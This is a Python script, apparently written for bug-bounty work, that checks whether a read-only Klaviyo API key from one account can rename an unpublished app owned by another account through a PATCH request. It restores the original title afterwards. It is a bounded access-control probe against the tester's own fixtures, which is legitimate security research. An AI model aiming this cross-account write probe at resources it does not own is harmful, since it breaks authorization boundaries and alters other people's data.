#!/usr/bin/env python3
"""One bounded B-read-key attempt to rename A's own unpublished app."""
from __future__ import annotations

import getpass
import json
import re
import urllib.error
import urllib.request

BASE = "https://a.klaviyo.com/api"
APP_ID = "01M5KVYJ27FBMSTHHM155VAX98"
ORIGINAL = "BC A OAuth Test 20261023"
PROBE = "BC A OAuth Probe 20261023"
REVISION = "2026-10-15.pre"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


def request(opener, path: str, key: str, *, method: str = "GET", body: bytes | None = None):
    req = urllib.request.Request(
        BASE + path,
        method=method,
        data=body,
        headers={
            "Authorization": "Klaviyo-API-Key " + key,
            "Accept": "application/vnd.api+json",
            "Content-Type": "application/vnd.api+json",
            "revision": REVISION,
            "User-Agent": "BB-Hunter-Workspace/1.0",
        },
    )
    try:
        with opener.open(req, timeout=12) as response:
            return response.status, response.read(65536)
    except urllib.error.HTTPError as error:
        return error.code, b""


def app_from_body(body: bytes):
    try:
        data = json.loads(body)["data"]
        attrs = data["attributes"]
        return data.get("id"), attrs.get("name", attrs.get("title")), attrs.get("status")
    except (ValueError, KeyError, TypeError):
        return None, None, None


def patch_title(opener, key: str, title: str):
    payload = {"data": {"type": "application", "id": APP_ID, "attributes": {"title": title}}}
    body = json.dumps(payload, separators=(",", ":")).encode()
    return request(opener, "/applications/" + APP_ID, key, method="PATCH", body=body)


def main():
    print("Klaviyo write-boundary helper is running. No key has been requested yet.")
    print("It will make one PATCH of A's own unpublished app, then verify and restore if needed.")
    if input("Type READY and press Enter to enable hidden key input: ").strip() != "READY":
        raise SystemExit("Cancelled; no requests sent")
    key = getpass.getpass("B Accounts+Applications Read key (hidden): ")
    if not re.fullmatch(r"pk_[A-Za-z0-9_-]{20,}", key):
        raise SystemExit("Invalid key format; no requests sent")
    opener = urllib.request.build_opener(NoRedirect)
    status, body = request(opener, "/accounts", key)
    if status != 200:
        raise SystemExit(f"B baseline HTTP {status}; stopped")
    try:
        ids = [item["id"] for item in json.loads(body)["data"]]
    except (ValueError, KeyError, TypeError):
        raise SystemExit("Unexpected baseline shape; stopped")
    if ids != ["SA2nwi"]:
        raise SystemExit("Key is not from B account; stopped")
    print("B baseline: HTTP 200, expected own account")
    status, body = request(opener, "/applications/" + APP_ID, key)
    response_id, title, app_status = app_from_body(body)
    if status != 200 or response_id != APP_ID:
        raise SystemExit(f"A fixture precheck HTTP {status}, expected resource ID not confirmed; stopped")
    print("A fixture precheck: HTTP 200, expected resource ID")
    print("B-visible title matches A UI:", title == ORIGINAL)
    print("B-visible status:", app_status if app_status in ("draft", "unpublished", "submitted_for_review", "published") else "other-or-null")
    if (title is not None and title != ORIGINAL) or app_status in ("submitted_for_review", "published"):
        raise SystemExit("A fixture changed or locked; stopped before PATCH")
    status, _ = patch_title(opener, key, PROBE)
    print("B read-only key PATCH A app: HTTP", status)
    check_status, check_body = request(opener, "/applications/" + APP_ID, key)
    _, check_title, _ = app_from_body(check_body)
    print("Post-PATCH read: HTTP", check_status)
    print("A title changed:", check_title == PROBE)
    if 200 <= status < 300 or check_title == PROBE:
        restore_status, _ = patch_title(opener, key, ORIGINAL)
        print("Restore PATCH: HTTP", restore_status)
        final_status, final_body = request(opener, "/applications/" + APP_ID, key)
        _, final_title, _ = app_from_body(final_body)
        print("Final original title restored:", final_status == 200 and final_title == ORIGINAL)
    elif check_status != 200:
        print("Owner UI verification needed: post-PATCH state unavailable")


if __name__ == "__main__":
    main()
